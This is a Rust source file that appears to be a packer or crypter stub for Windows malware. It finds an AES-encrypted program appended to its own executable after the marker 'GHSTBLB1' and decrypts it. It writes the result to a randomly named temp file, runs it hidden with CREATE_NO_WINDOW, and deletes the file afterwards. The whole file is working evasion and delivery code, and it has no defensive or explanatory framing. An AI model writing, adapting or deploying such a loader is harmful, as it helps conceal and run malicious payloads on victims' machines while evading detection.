use std::fs;
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::thread;
use std::time::Duration;

use aes::Aes256;
use cbc::Decryptor;
use cipher::{BlockDecryptMut, KeyIvInit, block_padding::Pkcs7};
use rand::Rng;

type AesCbcDec = Decryptor<Aes256>;

const MARKER: &[u8] = b"GHSTBLB1";

fn main() {
    let exe_path = std::env::current_exe().expect("no path");
    let exe = fs::read(&exe_path).expect("cannot read self");

    let mpos = find_last(&exe, MARKER).expect("no embedded payload");
    let blob = &exe[mpos + MARKER.len()..];

    if blob.len() < 56 {
        panic!("payload blob truncated");
    }
    let key: [u8; 32] = blob[0..32].try_into().unwrap();
    let iv: [u8; 16] = blob[32..48].try_into().unwrap();
    let ct_len = u64::from_le_bytes(blob[48..56].try_into().unwrap()) as usize;
    let ct = &blob[56..56 + ct_len];

    let dec = AesCbcDec::new_from_slices(&key, &iv).unwrap();
    let mut out = vec![0u8; ct.len()];
    let pt = dec
        .decrypt_padded_b2b_mut::<Pkcs7>(ct, &mut out)
        .expect("decrypt failed");

    // Random temp filename, hard to predict from disk
    let rnd: u32 = rand::thread_rng().gen();
    let tmp = std::env::temp_dir().join(format!("g{:x}{:x}.exe", rnd, std::process::id()));
    fs::write(&tmp, pt).expect("cannot write temp");

    // Execute hidden (CREATE_NO_WINDOW), wait for exit
    let _ = Command::new(&tmp)
        .creation_flags(0x0800_0000)
        .status();

    // Retry delete — handles unlock lag after process exit
    for _ in 0..10 {
        if fs::remove_file(&tmp).is_ok() {
            break;
        }
        thread::sleep(Duration::from_millis(200));
    }
}

fn find_last(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).rposition(|w| w == needle)
}
